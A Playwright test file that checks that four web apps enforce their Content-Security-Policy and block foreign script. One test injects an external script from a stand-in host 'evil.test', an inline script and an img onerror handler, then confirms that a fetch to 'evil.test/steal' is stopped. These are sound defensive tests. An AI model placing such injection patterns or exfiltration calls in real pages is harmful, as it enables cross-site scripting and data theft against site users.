// 24 Dec 2026: the page's rules are enforced (vite.config.ts writes them, the preview server sends them like Cloudflare does). Every app opens with none broken, and a foreign script does not run.
import { test, expect } from "@playwright/test";
import { setup } from "./helpers";

for (const app of ["customer", "kitchen", "rider", "admin"]) {
  test(`/${app}/ opens and breaks none of its own rules`, async ({ page, context }) => {
    const broken: string[] = [];
    page.on("console", (m) => { if (/Content Security Policy/i.test(m.text())) broken.push(m.text()); });
    await setup(context, page);
    const res = await page.goto(`/${app}/`);
    expect(res!.headers()["content-security-policy"]).toContain("script-src 'self' 'sha256-");
    await expect(page.locator("#root > *").first()).toBeVisible();
    await page.waitForTimeout(1500);
    expect(broken).toEqual([]);
  });
}

test("a script of somebody else does not run, wherever it stands", async ({ page, context }) => {
  await setup(context, page);
  await context.route("https://evil.test/**", (r) => r.fulfill({ contentType: "text/javascript", headers: { "access-control-allow-origin": "*" }, body: "window.__evil = 1" }));
  await page.goto("/customer/");
  await page.evaluate(() => {
    const a = document.createElement("script"); a.src = "https://evil.test/x.js"; document.head.append(a);
    const b = document.createElement("script"); b.textContent = "window.__evil = 2"; document.head.append(b);
    const c = document.createElement("img"); c.setAttribute("onerror", "window.__evil = 3"); c.src = "data:,"; document.body.append(c);
  });
  await page.waitForTimeout(800);
  expect(await page.evaluate(() => (window as unknown as { __evil?: number }).__evil ?? 0)).toBe(0);
  expect(await page.evaluate(() => fetch("https://evil.test/steal").then(() => "sent", () => "stopped"))).toBe("stopped");
});
